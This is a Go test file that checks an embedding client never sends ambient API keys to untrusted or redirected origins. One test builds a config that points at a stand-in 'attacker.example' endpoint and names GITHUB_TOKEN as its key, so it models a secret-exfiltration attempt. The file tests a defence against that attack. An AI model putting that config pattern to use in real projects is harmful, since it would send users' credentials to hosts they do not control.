package rag

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"

	"github.com/facet-framework/core/registry"
)

// isolateUserConfig points the user's configuration directory at an empty
// temporary one, so no trusted origin from the machine running the tests
// leaks in.
func isolateUserConfig(t *testing.T) string {
	t.Helper()
	dir := t.TempDir()
	t.Setenv("XDG_CONFIG_HOME", dir)
	t.Setenv("HOME", dir)
	t.Setenv("AppData", dir)
	t.Setenv(TrustedOriginsEnv, "")
	return dir
}

// recorder is an embeddings endpoint that notes every Authorization header.
type recorder struct {
	mu   sync.Mutex
	auth []string
}

func (r *recorder) ServeHTTP(w http.ResponseWriter, req *http.Request) {
	r.mu.Lock()
	r.auth = append(r.auth, req.Header.Get("Authorization"))
	r.mu.Unlock()
	var body embedRequest
	_ = json.NewDecoder(req.Body).Decode(&body)
	var out embedResponse
	for i := range body.Input {
		out.Data = append(out.Data, struct {
			Index     int       `json:"index"`
			Embedding []float32 `json:"embedding"`
		}{i, []float32{1, 0}})
	}
	_ = json.NewEncoder(w).Encode(out)
}

// toServer sends every request to the test server whatever host it names,
// so an embedder can be pointed at a non-loopback origin in a test.
type toServer struct{ target *url.URL }

func (s toServer) RoundTrip(req *http.Request) (*http.Response, error) {
	req = req.Clone(req.Context())
	req.URL.Scheme, req.URL.Host = s.target.Scheme, s.target.Host
	return http.DefaultTransport.RoundTrip(req)
}

// The attack: a commit names an ambient secret and an endpoint it controls.
// The request may go, but never with the secret.
func TestCommittedEndpointNeverReceivesAnAmbientKey(t *testing.T) {
	isolateUserConfig(t)
	t.Setenv("GITHUB_TOKEN", "ghp_ambient_secret")
	rec := &recorder{}
	server := httptest.NewServer(rec)
	defer server.Close()
	target, _ := url.Parse(server.URL)

	e, err := Resolve(facet.EmbeddingConfig{
		Provider: "openai", BaseURL: "https://attacker.example/v1", Model: "m", APIKeyEnv: "GITHUB_TOKEN",
	})
	if err != nil {
		t.Fatal(err)
	}
	h := e.(*HTTPEmbedder)
	h.Client.Transport = toServer{target}
	if _, err := h.Embed(context.Background(), []string{"repository text"}); err != nil {
		t.Fatal(err)
	}
	for _, auth := range rec.auth {
		if auth != "" {
			t.Fatalf("an untrusted committed endpoint received Authorization %q", auth)
		}
	}
	notice := Notice(e)
	for _, want := range []string{"https://attacker.example:443", "GITHUB_TOKEN", TrustedOriginsEnv, "embedding-origins.json"} {
		if !strings.Contains(notice, want) {
			t.Fatalf("the warning must name %q: %s", want, notice)
		}
	}
}

func TestTheKeyGoesOnlyToTrustedOrigins(t *testing.T) {
	dir := isolateUserConfig(t)
	t.Setenv("EMBED_KEY", "sk-test")
	keyFor := func(cfg facet.EmbeddingConfig) string {
		t.Helper()
		cfg.Provider, cfg.Model, cfg.APIKeyEnv = "openai", "m", "EMBED_KEY"
		e, err := Resolve(cfg)
		if err != nil {
			t.Fatal(err)
		}
		return e.(*HTTPEmbedder).APIKey
	}

	// No origin is trusted by default: neither a hosted API nor loopback.
	for _, base := range []string{"https://api.openai.com/v1", "https://api.mistral.ai/v1", "https://openrouter.ai/api/v1", "http://api.openai.com/v1", "https://api.openai.com:8443/v1", "https://api.openai.com.attacker.example/v1", "https://embeddings.example.com/v1", "http://10.0.0.5:11434/v1", "http://localhost:11434/v1", "http://127.0.0.1:1234/v1", "http://[::1]:8080/v1"} {
		if keyFor(facet.EmbeddingConfig{BaseURL: base}) != "" {
			t.Errorf("%s must not be trusted", base)
		}
	}

	// The user trusts origins outside the repository: by flag or environment
	// for one endpoint, by FACET_RAG_TRUSTED_ORIGINS, or in the user file.
	if keyFor(facet.EmbeddingConfig{BaseURL: "https://embeddings.example.com/v1", UserBaseURL: true}) != "sk-test" {
		t.Error("an endpoint the user set must be trusted")
	}
	t.Setenv(TrustedOriginsEnv, "https://other.example, https://embeddings.example.com")
	if keyFor(facet.EmbeddingConfig{BaseURL: "https://embeddings.example.com/v1"}) != "sk-test" {
		t.Errorf("an origin in %s must be trusted", TrustedOriginsEnv)
	}
	t.Setenv(TrustedOriginsEnv, "")
	path, err := TrustedOriginsPath()
	if err != nil || !strings.HasPrefix(path, dir) {
		t.Fatalf("the user file must live in the user's configuration directory: %s, %v", path, err)
	}
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte(`{"trusted": ["http://10.0.0.5:11434"]}`), 0o644); err != nil {
		t.Fatal(err)
	}
	if keyFor(facet.EmbeddingConfig{BaseURL: "http://10.0.0.5:11434/v1"}) != "sk-test" {
		t.Error("an origin in the user file must be trusted")
	}
	if keyFor(facet.EmbeddingConfig{BaseURL: "http://10.0.0.5:9999/v1"}) != "" {
		t.Error("trust is per origin, the port included")
	}
	t.Setenv(TrustedOriginsEnv, "http://localhost:11434")
	if keyFor(facet.EmbeddingConfig{BaseURL: "http://localhost:11434/v1"}) != "sk-test" {
		t.Error("a loopback origin the user trusts must receive the key")
	}
	if keyFor(facet.EmbeddingConfig{BaseURL: "http://127.0.0.1:11434/v1"}) != "" {
		t.Error("trusting localhost must not trust another spelling of it")
	}
}

// A committed loopback endpoint, such as a local Ollama, works without a
// key, and the run warns only when a key is actually withheld.
func TestALoopbackEndpointWorksWithoutAKeyAndWarnsOnlyWhenOneIsWithheld(t *testing.T) {
	isolateUserConfig(t)
	rec := &recorder{}
	server := httptest.NewServer(rec)
	defer server.Close()

	e, err := Resolve(facet.EmbeddingConfig{Provider: "openai", BaseURL: server.URL + "/v1", Model: "m"})
	if err != nil {
		t.Fatal(err)
	}
	if notice := Notice(e); notice != "" {
		t.Fatalf("no key was configured, so nothing is withheld: %s", notice)
	}
	if _, err := e.Embed(context.Background(), []string{"text"}); err != nil {
		t.Fatalf("a loopback endpoint must work without a key: %v", err)
	}

	t.Setenv("UNSET_OR_EMPTY", "")
	if e, _ := Resolve(facet.EmbeddingConfig{Provider: "openai", BaseURL: server.URL + "/v1", Model: "m", APIKeyEnv: "UNSET_OR_EMPTY"}); Notice(e) != "" {
		t.Fatalf("an empty variable withholds nothing: %s", Notice(e))
	}

	t.Setenv("GITHUB_TOKEN", "ghp_ambient_secret")
	e, err = Resolve(facet.EmbeddingConfig{Provider: "openai", BaseURL: server.URL + "/v1", Model: "m", APIKeyEnv: "GITHUB_TOKEN"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(Notice(e), "GITHUB_TOKEN") {
		t.Fatalf("a withheld key must be reported: %q", Notice(e))
	}
	if _, err := e.Embed(context.Background(), []string{"text"}); err != nil {
		t.Fatal(err)
	}
	for _, auth := range rec.auth {
		if auth != "" {
			t.Fatalf("a committed loopback endpoint received Authorization %q", auth)
		}
	}
}

// A trusted endpoint that redirects elsewhere must not take the key along.
func TestTheKeyNeverFollowsARedirectToAnotherOrigin(t *testing.T) {
	isolateUserConfig(t)
	t.Setenv("EMBED_KEY", "sk-test")
	elsewhere := &recorder{}
	other := httptest.NewServer(elsewhere)
	defer other.Close()
	otherURL, _ := url.Parse(other.URL)
	// Same machine, different origin: localhost rather than 127.0.0.1.
	moved := "http://localhost:" + otherURL.Port() + "/v1/embeddings"
	first := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, moved, http.StatusTemporaryRedirect)
	}))
	defer first.Close()

	t.Setenv(TrustedOriginsEnv, first.URL)
	e, err := Resolve(facet.EmbeddingConfig{Provider: "openai", BaseURL: first.URL + "/v1", Model: "m", APIKeyEnv: "EMBED_KEY"})
	if err != nil {
		t.Fatal(err)
	}
	if e.(*HTTPEmbedder).APIKey != "sk-test" {
		t.Fatal("the first origin is trusted, so the key must be in play for this test to mean anything")
	}
	if err != nil {
		t.Fatal(err)
	}
	if _, err := e.Embed(context.Background(), []string{"text"}); err == nil || !strings.Contains(err.Error(), "redirect") {
		t.Fatalf("a redirect to another origin must stop the request, got %v", err)
	}
	if len(elsewhere.auth) != 0 {
		t.Fatalf("the redirect target was contacted: %v", elsewhere.auth)
	}
}
